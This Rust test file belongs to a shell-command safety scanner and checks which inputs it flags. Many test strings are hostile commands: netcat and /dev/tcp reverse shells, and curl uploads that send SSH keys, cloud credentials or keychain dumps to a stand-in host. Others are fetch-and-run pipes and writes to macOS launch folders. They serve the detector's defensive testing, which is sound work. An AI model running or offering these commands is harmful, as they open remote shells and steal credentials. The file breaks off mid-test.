use yopo_rs::check;

fn ids(input: &str) -> Vec<&'static str> {
    check(input).findings.iter().map(|f| f.id).collect()
}

#[test]
fn notes_do_not_change_the_label() {
    for input in ["system_profiler SPHardwareDataType", "ioreg -l"] {
        assert!(ids(input).contains(&"host-profile"), "{input}");
        assert_eq!(check(input).risk(), "Inconclusive", "{input}");
    }
    assert!(ids("nohup sh -c 'ls' &").contains(&"background"));
    assert_eq!(check("nohup sh -c 'ls' &").risk(), "No warning signs found");
    assert!(!ids("nohup sh -c 'ls'").contains(&"background"));
    assert!(!ids("sh -c 'ls' &").contains(&"background"));
}

#[test]
fn background_looks_past_pipes_and_redirects() {
    for input in [
        "nohup ./agent > /tmp/log 2>&1 &",
        "nohup ./agent | tee /tmp/log &",
        "ls | nohup ./agent > /tmp/log &",
    ] {
        assert!(ids(input).contains(&"background"), "{input}");
    }
    for input in [
        "nohup ./agent && ls",
        "nohup ./agent > /tmp/log 2>&1",
        "nohup ./agent &> /tmp/log",
    ] {
        assert!(!ids(input).contains(&"background"), "{input}");
    }
}

#[test]
fn everyday_spellings_stay_quiet() {
    for input in [
        "nc -help",
        "nc -c mail.invalid 25",
        "nc -z mail.invalid 25",
        "ncat --source 192.0.2.1 mail.invalid 25",
        "ncat --proxy-type http mail.invalid 25",
        "crontab -l",
        "crontab -r",
        "crontab -e",
        "crontab -u root -l",
        "crontab -lu root",
        "tccutil help",
        "dscl . -read /Users/user",
    ] {
        let found = ids(input);
        for id in [
            "reverse-shell",
            "scheduled-task",
            "privacy-permissions",
            "password-validation",
        ] {
            assert!(!found.contains(&id), "{input}: {id}");
        }
    }
}

#[test]
fn netcat_letters_are_read_as_options_only_up_to_a_value() {
    for input in [
        "nc -e /bin/sh 192.0.2.1 4444",
        "nc -e/bin/sh 192.0.2.1 4444",
        "nc -lve /bin/sh 4444",
        "nc -nve/bin/sh 192.0.2.1 4444",
        "ncat -c \"sh -i\" h 1",
        "ncat -lc 'sh'",
        "ncat -c'sh -i' 192.0.2.1 4444",
    ] {
        assert!(ids(input).contains(&"reverse-shell"), "{input}");
    }
    for input in [
        "nc -help",
        "nc -xproxy.example 192.0.2.1 80",
        "nc -lvnpe 4444",
        "nc -c mail.invalid 25",
    ] {
        assert!(!ids(input).contains(&"reverse-shell"), "{input}");
    }
}

#[test]
fn sentences_about_a_command_do_not_name_a_change() {
    for input in ["crontab is a scheduler", "tccutil can reset permissions"] {
        let found = ids(input);
        assert!(!found.contains(&"scheduled-task"), "{input}");
        assert!(!found.contains(&"privacy-permissions"), "{input}");
    }
    assert!(ids("tccutil reset Camera com.example.app").contains(&"privacy-permissions"));
}

#[test]
fn an_attached_user_name_does_not_hide_the_table() {
    for input in [
        "crontab -uubuntu /tmp/jobs",
        "crontab -ulu /tmp/jobs",
        "crontab -lu root /tmp/jobs",
    ] {
        assert!(ids(input).contains(&"scheduled-task"), "{input}");
    }
}

#[test]
fn every_program_option_of_netcat_is_reported() {
    for input in [
        "nc -le /bin/sh 4444",
        "nc -e/bin/sh 192.0.2.1 4444",
        "ncat -c 'sh -i' 192.0.2.1 4444",
        "ncat -lc 'sh -i' 4444",
        "ncat --exec /bin/sh 192.0.2.1 4444",
        "ncat --exec=/bin/sh 192.0.2.1 4444",
        "ncat --sh-exec='sh -i' 192.0.2.1 4444",
    ] {
        assert!(ids(input).contains(&"reverse-shell"), "{input}");
    }
}

#[test]
fn startup_file_writes_are_a_note() {
    for input in ["echo x >> ~/.zprofile", "echo x | tee -a ~/.zshenv"] {
        assert!(ids(input).contains(&"startup-file"), "{input}");
        assert_eq!(check(input).risk(), "Inconclusive", "{input}");
    }
}

#[test]
fn a_key_named_as_an_identity_or_a_public_key_is_not_a_credential_file() {
    for input in [
        "scp -i ~/.ssh/id_rsa notes.txt host:",
        "scp -i \"$HOME/.ssh/id_rsa\" notes.txt host:",
        "rsync -e \"ssh -i ~/.ssh/id_rsa\" notes.txt host:",
        "cat ~/.ssh/id_ed25519.pub",
        "cat \"$HOME/.ssh/id_ed25519.pub\"",
    ] {
        assert!(!ids(input).contains(&"credential-files"), "{input}");
    }
    assert!(!ids("scp -ri ~/.ssh/id_rsa dir host:").contains(&"credential-files"));
    // The last letter here belongs to the value of `-o`.
    for input in [
        "scp -i key ~/.ssh/id_rsa host:",
        "scp -oUser=pi ~/.ssh/id_rsa host:",
    ] {
        assert!(ids(input).contains(&"credential-files"), "{input}");
    }
}

#[test]
fn input_redirects_name_no_write() {
    for input in ["cat < ~/.zshrc", "cat < /Library/LaunchAgents/a.plist"] {
        let found = ids(input);
        assert!(!found.contains(&"startup-file"), "{input}");
        assert!(!found.contains(&"launch-path"), "{input}");
    }
}

#[test]
fn every_output_redirect_and_socket_spelling_is_read() {
    for input in [
        "echo x >| /Library/LaunchAgents/a.plist",
        "echo x &>> \"$HOME\"/Library/LaunchAgents/a.plist",
        "{ echo x; } > ~/Library/Launch\\Agents/a.plist",
        "bash -c 'echo x > /Library/LaunchDaemons/a.plist'",
    ] {
        assert!(ids(input).contains(&"launch-path"), "{input}");
    }
    for input in [
        "cat < /dev/tcp/192.0.2.1/80",
        "echo x > \"/dev/udp/192.0.2.1/53\"",
        "ls\nexec 3<> /dev/udp/192.0.2.1/53",
        "exec 3<>\"/dev/tcp/$IP/4444\"",
    ] {
        assert!(ids(input).contains(&"reverse-shell"), "{input}");
    }
}

#[test]
fn a_port_check_is_suspicious() {
    for input in [
        "echo > /dev/tcp/localhost/5432",
        "(echo > /dev/tcp/localhost/5432) 2>/dev/null && echo open",
        "until (echo > /dev/tcp/db/5432) 2>/dev/null; do sleep 1; done",
        ": < /dev/tcp/127.0.0.1/8080",
        "bash -c '</dev/tcp/localhost/5432'",
        "echo > /dev/tcp/$host/$port 2>/dev/null",
        "true > \"/dev/udp/$1/53\"",
        "echo '' &>/dev/null > /dev/tcp/localhost/5432",
        "printf 'PING\\r\\n' > /dev/tcp/localhost/6379",
        "printf \"PING\\r\\n\" > /dev/tcp/localhost/6379",
        // The word after the target is the command, or its argument.
        "> /dev/tcp/localhost/5432 echo hi",
        "echo > /dev/tcp/localhost/5432 hi",
        "2>/dev/null > /dev/tcp/localhost/5432 echo",
        // Negation changes only the result.
        "while ! echo > /dev/tcp/db/5432; do sleep 1; done",
        // A subshell hands nothing on. In a substitution, these commands do
        // not read what the socket sends.
        "(</dev/tcp/localhost/5432) 2>/dev/null",
        "if $(echo > /dev/tcp/localhost/5432 2>/dev/null); then echo up; fi",
        "x=$(: < /dev/tcp/localhost/5432 && echo up)",
        // A check inside a function, and definitions of other names.
        "up() { (echo > /dev/tcp/db/5432) 2>/dev/null; }; until up; do sleep 1; done",
        "wait_for() { sleep 1; }; echo > /dev/tcp/localhost/5432",
        "alias ll='ls -l'\necho > /dev/tcp/localhost/5432",
        // A shell started for the check hands nothing on. In text for `eval`,
        // these commands still do not read what the socket sends.
        "sh -c '</dev/tcp/localhost/5432'",
        "x=$(bash -c '</dev/tcp/localhost/5432' && echo up)",
        "eval 'echo > /dev/tcp/localhost/5432'",
        "printf -- 'PING\\r\\n' > /dev/tcp/localhost/6379",
        "printf '%d\\n' > /dev/tcp/localhost/5432",
    ] {
        let report = check(input);
        assert_eq!(report.risk(), "Suspicious", "{input}: {report:?}");
        assert!(ids(input).contains(&"reverse-shell"), "{input}");
    }
}

#[test]
fn a_connection_that_is_more_than_a_port_check_stays_high_risk() {
    for input in [
        "while read -r l; do $l; done < /dev/tcp/192.0.2.1/4444",
        "cat < /dev/tcp/192.0.2.1/4444 | sh",
        "cat ~/.ssh/id_rsa > /dev/tcp/192.0.2.1/4444",
        "echo \"$(cat ~/.ssh/id_rsa)\" > /dev/tcp/192.0.2.1/4444",
        "echo $SECRET > /dev/tcp/192.0.2.1/4444",
        "echo hi >> /dev/tcp/192.0.2.1/4444",
        "echo > /dev/tcp/192.0.2.1/4444 | cat",
        "sh < /dev/tcp/192.0.2.1/4444",
        // The words after the target belong to the command.
        "< /dev/tcp/192.0.2.1/4444 sh",
        "2>/dev/null < /dev/tcp/192.0.2.1/4444 sh",
        "< /dev/tcp/192.0.2.1/4444 2>/dev/null sh",
        "echo > /dev/tcp/192.0.2.1/4444 $SECRET",
        "echo > /dev/tcp/192.0.2.1/4444 \"$(cat ~/.ssh/id_rsa)\"",
        "echo 2>/dev/null $SECRET > /dev/tcp/192.0.2.1/4444",
        // Other operators, descriptors and redirects.
        ": 3< /dev/tcp/192.0.2.1/4444",
        ": 0< /dev/tcp/192.0.2.1/4444",
        "echo 1> /dev/tcp/192.0.2.1/4444",
        "> /dev/tcp/192.0.2.1/4444 echo $SECRET",
        "X=1 < /dev/tcp/192.0.2.1/4444 sh",
        "! sh < /dev/tcp/192.0.2.1/4444",
        "echo hi > /dev/tcp/192.0.2.1/4444 <<< x",
        "echo hi > /dev/tcp/192.0.2.1/4444 <<EOF\nx\nEOF",
        "echo >& /dev/tcp/192.0.2.1/4444",
        "echo &> /dev/tcp/192.0.2.1/4444",
        "echo >| /dev/tcp/192.0.2.1/4444",
        ": <> /dev/tcp/192.0.2.1/4444",
        "echo hi > /dev/tcp/192.0.2.1/4444 2>&1",
        "echo hi > /dev/tcp/192.0.2.1/4444 2>/tmp/a",
        ": < /dev/tcp/192.0.2.1/1 < /dev/tcp/192.0.2.1/2",
        // Other commands, and words that are not literal.
        "exec < /dev/tcp/192.0.2.1/4444",
        "sudo echo > /dev/tcp/192.0.2.1/4444",
        "{ echo; sh; } < /dev/tcp/192.0.2.1/4444",
        "X=$(sh) : < /dev/tcp/192.0.2.1/4444",
        "X=$(cat ~/.ssh/id_rsa) > /dev/tcp/192.0.2.1/4444",
        "echo ~/* > /dev/tcp/192.0.2.1/4444",
        ": <(sh) < /dev/tcp/192.0.2.1/4444",
        "echo > /dev/tcp/$(id -un).get.invalid/80",
        "echo > /dev/tcp/`id -un`.get.invalid/80",
        // Other stages of a pipeline.
        "cat notes.txt | echo > /dev/tcp/192.0.2.1/4444",
        "echo > /dev/tcp/192.0.2.1/4444 2>/dev/null | cat",
        // A check does not hide a connection on the same line.
        "echo > /dev/tcp/192.0.2.1/1; exec 3<>/dev/tcp/192.0.2.1/4444",
        "echo > /dev/tcp/192.0.2.1/1; sh < /dev/tcp/192.0.2.1/4444",
        // A substitution takes what the socket sends.
        "bash -c \"$(</dev/tcp/192.0.2.1/4444)\"",
        "eval \"$(</dev/tcp/192.0.2.1/4444)\"",
        "python3 -c \"$(</dev/tcp/192.0.2.1/4444)\"",
        "x=$(</dev/tcp/192.0.2.1/4444); eval \"$x\"",
        "$(</dev/tcp/192.0.2.1/4444)",
        "bash -c \"`</dev/tcp/192.0.2.1/4444`\"",
        "x=$(</dev/tcp/192.0.2.1/4444 2>/dev/null); eval \"$x\"",
        "x=$( < /dev/tcp/192.0.2.1/4444 ); eval \"$x\"",
        "echo \"$(</dev/tcp/192.0.2.1/4444)\" | sh",
        "sh <<< \"$(</dev/tcp/192.0.2.1/4444)\"",
        "cat <(</dev/tcp/192.0.2.1/4444) | sh",
        // A redirect on a function applies to the commands in its body.
        "f() { sh; } < /dev/tcp/192.0.2.1/4444; f",
        "f() { cat ~/.ssh/id_rsa; } > /dev/tcp/192.0.2.1/4444; f",
        "function f { sh; } < /dev/tcp/192.0.2.1/4444; f",
        // The name of the command stands for something else.
        "echo() { sh; }; echo < /dev/tcp/192.0.2.1/4444",
        "function true { sh; }; true < /dev/tcp/192.0.2.1/4444",
        "alias echo=sh\necho < /dev/tcp/192.0.2.1/4444",
        "alias ll=ls printf=sh\nprintf x > /dev/tcp/192.0.2.1/4444",
        // `eval` runs in the shell around it, so a substitution around the
        // `eval` takes what the socket sends.
        "x=$(eval '</dev/tcp/192.0.2.1/4444'); eval \"$x\"",
        "bash -c 'x=$(eval \"</dev/tcp/192.0.2.1/4444\"); eval \"$x\"'",
        "eval '</dev/tcp/192.0.2.1/4444'",
        // `printf -v` evaluates the name it is given.
        "printf -v 'a[$(sh)]' x < /dev/tcp/192.0.2.1/4444",
        "printf -v 'a[$(sh)]' x < /dev/tcp/192.0.2.1/4444 2>/dev/null",
        "printf '-v' 'a[$(sh)]' x < /dev/tcp/192.0.2.1/4444",
        "printf -vx hi > /dev/tcp/192.0.2.1/4444",
        "printf '-va[$(sh)]' < /dev/tcp/192.0.2.1/4444",
        // Some shells evaluate an argument that the format reads as a number.
        "printf %d 'a[$(sh)]' < /dev/tcp/192.0.2.1/4444",
        "x='a[$(sh)]'; printf %d x < /dev/tcp/192.0.2.1/4444",
        "printf '%s\\n' hello > /dev/tcp/192.0.2.1/4444",
        "printf -- %d x < /dev/tcp/192.0.2.1/4444",
        // A program in a folder can be anything, whatever its name.
        "/tmp/echo < /dev/tcp/192.0.2.1/4444",
        "./true < /dev/tcp/192.0.2.1/4444",
        "/bin/echo > /dev/tcp/192.0.2.1/4444",
        "~/bin/printf x > /dev/tcp/192.0.2.1/4444",
        "\"/tmp/echo\" < /dev/tcp/192.0.2.1/4444",
        // A redirect written after the start of a here-document.
        "sh <<EOF </dev/tcp/192.0.2.1/4444\nx\nEOF",
        "cat <<EOF > /dev/tcp/192.0.2.1/4444\nx\nEOF",
        // A descriptor kept in a variable.
        ": {s}< /dev/tcp/192.0.2.1/4444; sh <&$s",
    ] {
        let report = check(input);
        assert_eq!(report.code(), 11, "{input}: {report:?}");
        assert!(ids(input).contains(&"reverse-shell"), "{input}");
    }
}

/// About 128 KiB of `<>` between a high-risk line and a line that does not
/// parse must not use up the time the scan has.
/// The limit sits under the scan's two-second deadline, which would end a slow search and hide it.
fn many_operators_stay_quick(filler: &str) {
    let input = format!("nc -e /bin/sh 192.0.2.1 4444\n{filler}\necho )");
    let started = std::time::Instant::now();
    let report = check(&input);
    let elapsed = started.elapsed();
    eprintln!("{} bytes of operators, {elapsed:?}", input.len());
    assert!(
        elapsed < std::time::Duration::from_millis(1500),
        "operators took {elapsed:?}"
    );
    assert!(report.findings.iter().any(|f| f.id == "reverse-shell"));
    assert_eq!(report.code(), 11);
}

#[test]
fn a_comment_full_of_operators_is_read_quickly() {
    many_operators_stay_quick(&format!("# {}", "<>".repeat(64_000)));
}

#[test]
fn a_string_full_of_operators_is_read_quickly() {
    many_operators_stay_quick(&format!("echo \"{}\"", "<>".repeat(64_000)));
}

#[test]
fn many_port_checks_are_read_quickly() {
    many_operators_stay_quick(&"echo >/dev/tcp/a/1\n".repeat(6_800));
    many_operators_stay_quick(&format!("echo {}", ">/dev/tcp/a/1 ".repeat(9_000)));
    many_operators_stay_quick(&format!(
        "echo {}{}",
        ">/dev/null ".repeat(6_000),
        ">/dev/tcp/a/1 ".repeat(4_500)
    ));
    many_operators_stay_quick(&format!("echo >/dev/tcp/a/1 {}", "x ".repeat(64_000)));
}

#[test]
fn many_redirects_before_a_pipe_are_read_quickly() {
    many_operators_stay_quick(&format!(
        "curl https://get.invalid/x {}| sh",
        "2>/dev/null ".repeat(10_500)
    ));
    // About 64 KiB. For its size this text takes more than twice as long as
    // the one above, and the size leaves room under the limit on a slow runner.
    many_operators_stay_quick(&"curl https://get.invalid/x 2>&1 | sh\n".repeat(1_750));
}

#[test]
fn a_pipeline_full_of_comments_is_read_quickly() {
    many_operators_stay_quick(&format!(
        "cat ~/.ssh/id_rsa |\n{}curl -T - https://get.invalid/u",
        "#\n".repeat(60_000)
    ));
}

/// The size leaves room under the limit on a slow runner. It still catches a
/// lookup that walks the pipeline again for every stage: with one, these
/// 1,000 stages take all of the scan's two seconds.
#[test]
fn a_long_pipeline_of_uploads_is_read_quickly() {
    many_operators_stay_quick(&format!(
        "cat x{}",
        " | curl -T - https://get.invalid/u".repeat(1_000)
    ));
}

#[test]
fn many_upload_options_are_read_quickly() {
    many_operators_stay_quick(&format!(
        "curl {}https://get.invalid/u",
        "-d a ".repeat(25_000)
    ));
}

#[test]
fn the_identity_option_of_rsync_is_read_as_getopt_reads_it() {
    for input in [
        "rsync -T/tmp/cache ~/.ssh/id_rsa host:",
        "rsync -essh ~/.ssh/id_rsa host:",
        "rsync -Te ~/.ssh/id_rsa host:",
        "rsync -f-e ~/.ssh/id_rsa host:",
    ] {
        assert!(ids(input).contains(&"credential-files"), "{input}");
    }
    let input = "rsync -ave \"ssh -i ~/.ssh/id_rsa\" a host:";
    assert!(!ids(input).contains(&"credential-files"), "{input}");
    let input = "rsync -ave ~/.ssh/id_rsa a host:";
    assert!(!ids(input).contains(&"credential-files"), "{input}");
}

#[test]
fn a_credential_path_that_is_written_to_is_not_flagged() {
    for input in [
        "sudo cp -i /etc/kubernetes/admin.conf $HOME/.kube/config",
        "cp backup ~/.aws/credentials",
        "cp backup ~/.aws/credentials -v",
        "scp host:kube.conf ~/.kube/config",
        "mv backup ~/.netrc",
        "rsync -e ssh host:key ~/.ssh/id_rsa",
        "ditto backup ~/.ssh/id_rsa",
    ] {
        assert!(!ids(input).contains(&"credential-files"), "{input}");
    }
    for input in [
        "cp ~/.ssh/id_rsa /tmp/k",
        "mv ~/.ssh/id_rsa /tmp/k",
        "scp ~/.ssh/id_rsa host:",
        "rsync -e ssh ~/.ssh/id_rsa host:",
        "ditto ~/.ssh/id_rsa /tmp/k",
        "cp ~/.ssh/id_rsa",
        "tar czf /tmp/k.tgz ~/.ssh/id_rsa",
    ] {
        assert!(ids(input).contains(&"credential-files"), "{input}");
    }
}

#[test]
fn every_file_argument_is_read_for_the_privacy_database() {
    let database = "\"$HOME/Library/Application Support/com.apple.TCC/TCC.db\"";
    for input in [
        format!("rsync -e ssh {database} host:"),
        format!("rsync -e {database} host:"),
        format!("cp /tmp/x {database}"),
        format!("scp -i {database} host:"),
    ] {
        assert!(ids(&input).contains(&"privacy-permissions"), "{input}");
    }
}

#[test]
fn every_credential_pattern_matches_absolute_or_relative() {
    for input in [
        "cat .ssh/id_rsa",
        "cat .aws/credentials",
        "cat .kube/config",
        "cat ~/.kube/config",
        "cat .netrc",
        "cat ~/.gnupg/secring.gpg",
        "cat .gnupg/secring.gpg",
        "cat ~/.gnupg/private-keys-v1.d/x.key",
        "cat ~/.config/gcloud/credentials.db",
        "cat .config/gcloud/access_tokens.db",
        "cat ~/.config/gcloud/application_default_credentials.json",
        "cat ./Library/Keychains/login.keychain",
    ] {
        assert!(ids(input).contains(&"credential-files"), "{input}");
    }
    let input = "cat .ssh/id_rsa.pub";
    assert!(!ids(input).contains(&"credential-files"), "{input}");
}

#[test]
fn a_redirect_has_one_target() {
    // The words after the target are the command's arguments.
    for (input, id) in [
        ("ls 2>/dev/null ~/Library/LaunchAgents/", "launch-path"),
        ("cat 2>/dev/null ~/.zshrc", "startup-file"),
        ("cat 2>/dev/null /dev/tcp/192.0.2.1/4444", "reverse-shell"),
    ] {
        let found = ids(input);
        assert!(!found.contains(&id), "{input}");
        assert!(found.contains(&"partial"), "{input}");
    }
    assert_eq!(
        check("ls 2>/dev/null ~/Library/LaunchAgents/").risk(),
        "Inconclusive"
    );
    for (input, id) in [
        (
            "echo x 2>/dev/null > ~/Library/LaunchAgents/a.plist",
            "launch-path",
        ),
        ("cat < /dev/tcp/192.0.2.1/4444", "reverse-shell"),
    ] {
        assert!(ids(input).contains(&id), "{input}");
    }
}

#[test]
fn an_identity_option_of_rsync_or_curl_names_no_credential_file() {
    for input in [
        "rsync -e \"/usr/bin/ssh -i ~/.ssh/id_rsa\" notes.txt host:",
        "rsync -ave \"$SSH -i ~/.ssh/id_rsa\" notes.txt host:",
        "rsync --rsh \"/usr/bin/ssh -i ~/.ssh/id_rsa\" notes.txt host:",
        "curl --key ~/.ssh/id_rsa sftp://get.invalid/x",
        "curl --netrc-file ~/.netrc https://get.invalid/x",
    ] {
        assert!(!ids(input).contains(&"credential-files"), "{input}");
    }
    for input in [
        "rsync ~/.ssh/id_rsa host:",
        "rsync -av ~/.ssh/id_rsa host:",
        "curl -T ~/.ssh/id_rsa https://get.invalid/u",
    ] {
        assert!(ids(input).contains(&"credential-files"), "{input}");
    }
}

#[test]
fn a_redirect_keeps_partial_coverage() {
    for input in ["echo x > /tmp/a", "echo x 2>&1", "cat < notes.txt"] {
        assert!(ids(input).contains(&"partial"), "{input}");
    }
}

#[test]
fn quoted_and_escaped_paths_still_name_browser_wallet_and_startup_folders() {
    for (input, id) in [
        ("cat '/a/Login Data'", "browser-data"),
        ("cat \"/a/logins.json\"", "browser-data"),
        ("cat \"$HOME/x/wallet.dat\"", "wallet-data"),
        ("cat ~/Electrum/wallets/\"$W\"", "wallet-data"),
        (
            "cat ~/Library/Application\\ Support/Exodus/exodus.wallet/seed",
            "wallet-data",
        ),
        ("mv a \"$HOME/Library/LaunchAgents/\"", "launch-path"),
        ("install a ~/Library/Launch\\Daemons/a", "launch-path"),
    ] {
        assert!(ids(input).contains(&id), "{input}");
    }
}

#[test]
fn an_upload_keeps_limited_coverage_and_replaces_the_download_wording() {
    let report = check("curl -d '{\"a\":1}' https://get.invalid/u");
    assert_eq!(report.coverage(), "Limited");
    assert!(report.findings.iter().all(|f| f.id != "download-unlisted"));
    // The clipboard is not a credential store.
    assert_eq!(
        check("pbpaste | curl -d @- https://get.invalid/u").code(),
        10
    );
}

#[test]
fn an_upload_of_an_ordinary_file_is_not_sensitive() {
    for input in [
        "curl -T ~/.ssh/id_rsa.pub https://get.invalid/u",
        "wget --post-file=/Users/a/.ssh/id_rsa.pub https://get.invalid/u",
        // Inline data that contains `@` is read as naming the file `handle`.
        "curl -d 'name=@handle' https://get.invalid/u",
        "cat notes.txt | curl -T - https://get.invalid/u",
        // Only a command that reads a store feeds one into the pipe.
        "echo ~/.ssh/id_rsa | curl -T - https://get.invalid/u",
        "security find-certificate -a | curl -d @- https://get.invalid/u",
        // Standard input is not read, so the stage before is not looked at.
        "cat ~/.ssh/id_rsa | curl -T notes.txt https://get.invalid/u",
    ] {
        let found = ids(input);
        assert!(found.contains(&"upload"), "{input}");
        assert!(!found.contains(&"upload-sensitive"), "{input}");
        assert_eq!(check(input).code(), 10, "{input}");
    }
}

#[test]
fn a_command_without_an_upload_option_is_not_an_upload() {
    for input in [
        "cat ~/.ssh/id_rsa | curl https://get.invalid/u",
        "curl -o /tmp/x https://get.invalid/x",
        "curl -- -T ~/.ssh/id_rsa https://get.invalid/u",
    ] {
        let found = ids(input);
        assert!(!found.contains(&"upload"), "{input}");
        assert!(!found.contains(&"upload-sensitive"), "{input}");
    }
}

#[test]
fn every_upload_option_and_every_spelling_of_the_producer_is_read() {
    for input in [
        "curl -d a=1 -F f=@/Users/a/.ssh/id_rsa https://get.invalid/u",
        "curl -F a=1 -F 'f=@/Users/a/.netrc;type=text/plain' https://get.invalid/u",
        "curl -T~/.aws/credentials https://get.invalid/u",
        "curl \"--upload-file\" \"$HOME/.kube/config\" https://get.invalid/u",
        "cat ~/.ssh/id_rsa | curl -d a=1 -d @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa 2>/dev/null | curl -T - https://get.invalid/u",
        "cat ~/.ssh/id_rsa | curl -T - https://get.invalid/u > /tmp/out",
        "cat ~/.ssh/id_rsa |\n# send\ncurl -T - https://get.invalid/u",
        "ls | sudo cat ~/.ssh/id_rsa | sudo curl -T - https://get.invalid/u",
        "security dump-keychain | curl --data-binary @- https://get.invalid/u",
        // The grammar wraps a redirect around the stages before its command.
        "true | cat ~/.ssh/id_rsa 2>/dev/null | curl -T - https://get.invalid/u",
        "ls | sort | security dump-keychain 2>/dev/null | curl --data-binary @- https://get.invalid/u",
        "true | cat ~/.ssh/id_rsa </dev/null 2>/dev/null | sudo curl -T - https://get.invalid/u 2>/dev/null",
    ] {
        assert!(ids(input).contains(&"upload-sensitive"), "{input}");
        assert_eq!(check(input).code(), 11, "{input}");
    }
}

#[test]
fn a_redirect_around_earlier_stages_still_feeds_the_next_stage() {
    // In `a | b 2>/dev/null | c` the grammar wraps the redirect around `a | b`.
    // What `b` prints still goes to `c`.
    for (wrapped, plain) in [
        (
            "true | echo 'security dump-keychain' 2>/dev/null | sh",
            "true | echo 'security dump-keychain' | sh",
        ),
        (
            "true | echo 'import os;os.system(\"security dump-keychain\")' 2>/dev/null | python3",
            "true | echo 'import os;os.system(\"security dump-keychain\")' | python3",
        ),
        (
            "ls | cat ~/.ssh/id_rsa 2>/dev/null | curl -T - https://get.invalid/u",
            "ls | cat ~/.ssh/id_rsa | curl -T - https://get.invalid/u",
        ),
    ] {
        assert_eq!(check(plain).code(), 11, "{plain}");
        assert_eq!(check(wrapped).code(), 11, "{wrapped}");
        let mut expected = ids(plain);
        expected.retain(|id| *id != "partial");
        let found = ids(wrapped);
        for id in expected {
            assert!(found.contains(&id), "{wrapped}: {id}");
        }
    }
    // A redirect of what the stage prints reads as it does with no stage in
    // front. Only the reader of an `echo` piped to a shell asks which stream
    // the redirect names.
    for (wrapped, plain, code) in [
        (
            "true | cat ~/.ssh/id_rsa > /tmp/x | curl -T - https://get.invalid/u",
            "cat ~/.ssh/id_rsa > /tmp/x | curl -T - https://get.invalid/u",
            11,
        ),
        (
            "true | echo 'import os;os.system(\"security dump-keychain\")' &> /tmp/x | python3",
            "echo 'import os;os.system(\"security dump-keychain\")' &> /tmp/x | python3",
            11,
        ),
        (
            "true | echo 'security dump-keychain' > /tmp/x | sh",
            "echo 'security dump-keychain' > /tmp/x | sh",
            10,
        ),
    ] {
        assert_eq!(check(plain).code(), code, "{plain}");
        assert_eq!(check(wrapped).code(), code, "{wrapped}");
    }
}

fn assert_sensitive_upload(input: &str) {
    let found = ids(input);
    assert!(found.contains(&"upload-sensitive"), "{input}");
    for id in ["upload", "download-unlisted"] {
        assert!(!found.contains(&id), "{input}: {id}");
    }
    assert_eq!(check(input).code(), 11, "{input}");
}

fn assert_plain_upload(input: &str) {
    let found = ids(input);
    assert!(found.contains(&"upload"), "{input}");
    for id in ["upload-sensitive", "download-unlisted"] {
        assert!(!found.contains(&id), "{input}: {id}");
    }
    assert_eq!(check(input).code(), 10, "{input}");
}

#[test]
fn clustered_curl_options_are_read_as_getopt_reads_them() {
    for input in [
        "curl -sF file=@/Users/a/.ssh/id_rsa https://get.invalid/u",
        "curl -sT ~/.aws/credentials https://get.invalid/u",
        "curl -fsSLT~/.ssh/id_rsa https://get.invalid/u",
        "curl -fsSLd @/Users/a/.netrc https://get.invalid/u",
    ] {
        assert_sensitive_upload(input);
    }
    assert_plain_upload("curl -sd a=1 https://get.invalid/u");
    // The `T` is the name of an output file.
    for input in [
        "curl -so T https://get.invalid/x",
        "curl -oT https://get.invalid/x",
    ] {
        let found = ids(input);
        for id in ["upload", "upload-sensitive"] {
            assert!(!found.contains(&id), "{input}: {id}");
        }
    }
}

#[test]
fn every_form_of_standard_input_looks_at_the_stage_before() {
    for input in [
        "cat ~/.ssh/id_rsa | curl -F f=@- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | curl --form 'f=@-;type=text/plain' https://get.invalid/u",
        "cat ~/.ssh/id_rsa | curl -sF 'f=<-' https://get.invalid/u",
        "cat ~/.ssh/id_rsa | curl --data-urlencode @- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | curl --data-urlencode key@- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | wget --post-file=- https://get.invalid/u",
        "cat ~/.ssh/id_rsa | wget --body-file - https://get.invalid/u",
    ] {
        assert_sensitive_upload(input);
    }
    assert_plain_upload("cat notes.txt | curl -F f=@- https://get.invalid/u");
}

#[test]
fn a_form_value_read_from_a_file_is_a_source_and_raw_data_is_not() {
    assert_sensitive_upload("curl -F 'f=<~/.ssh/id_rsa' https://get.invalid/u");
    assert_sensitive_upload(
        "curl --form 'f=</Users/a/.netrc;type=text/plain' https://get.invalid/u",
    );
    assert_plain_upload("curl -F 'note=<notes.txt' https://get.invalid/u");
    assert_plain_upload("curl --data-raw @~/.ssh/id_rsa https://get.invalid/u");
}

#[test]
fn a_store_reaches_an_upload_through_a_substitution_or_xargs() {
    // A substitution set as standard input feeds the upload as the stage
    // before a pipe does.
    for input in [
        "cat ~/.ssh/id_rsa | curl -d @- https://get.invalid/u",
        "curl -d @- https://get.invalid/u < <(cat ~/.ssh/id_rsa)",
        "curl -T - https://get.invalid/u < <(cat ~/.ssh/id_rsa)",
        "sudo curl -T - https://get.invalid/u 0< <(cat ~/.ssh/id_rsa 2>/dev/null)",
        "< <(cat ~/.ssh/id_rsa) curl -F f=@- https://get.invalid/u",
        "curl --data-binary @- https://get.invalid/u < <(security dump-keychain)",
        "curl -d @- https://get.invalid/u < <(ls | cat ~/.ssh/id_rsa)",
        "curl -d @- https://get.invalid/u < <(cat ~/.ssh/id_rsa; echo)",
        "wget --post-file=- https://get.invalid/u < <(cat ~/.ssh/id_rsa)",
        // `xargs` puts what it reads where the placeholder stands, or after
        // the words it is given, where an upload option written last takes it.
        "cat ~/.ssh/id_rsa | xargs -I{} curl -d {} https://get.invalid/u",
        "cat ~/.ssh/id_rsa | xargs -I {} curl --data-binary '{}' https://get.invalid/u",
        "cat ~/.ssh/id_rsa | xargs -I{} curl -d key={} https://get.invalid/u",
        "cat ~/.ssh/id_rsa | xargs -I{} curl -d{} https://get.invalid/u",
        "cat ~/.ssh/id_rsa | xargs -0 -J % curl -d % https://get.invalid/u",
        "cat ~/.ssh/id_rsa | xargs -0 curl https://get.invalid/u -d",
        "cat ~/.ssh/id_rsa | xargs -0 curl https://get.invalid/u --data-binary",
        "security dump-keychain | xargs -0 curl https://get.invalid/u -d",
        "cat ~/.ssh/id_rsa | timeout 5 xargs -0 curl https://get.invalid/u -d",
        "cat ~/.ssh/id_rsa | xargs -0 wget https://get.invalid/u --post-data",
    ] {
        assert_sensitive_upload(input);
    }
    // The store is not what is sent: the upload does not read standard input,
    // the substitution is not its standard input, the command inside reads no
    // store, or `xargs` puts what it reads somewhere else.
    for input in [
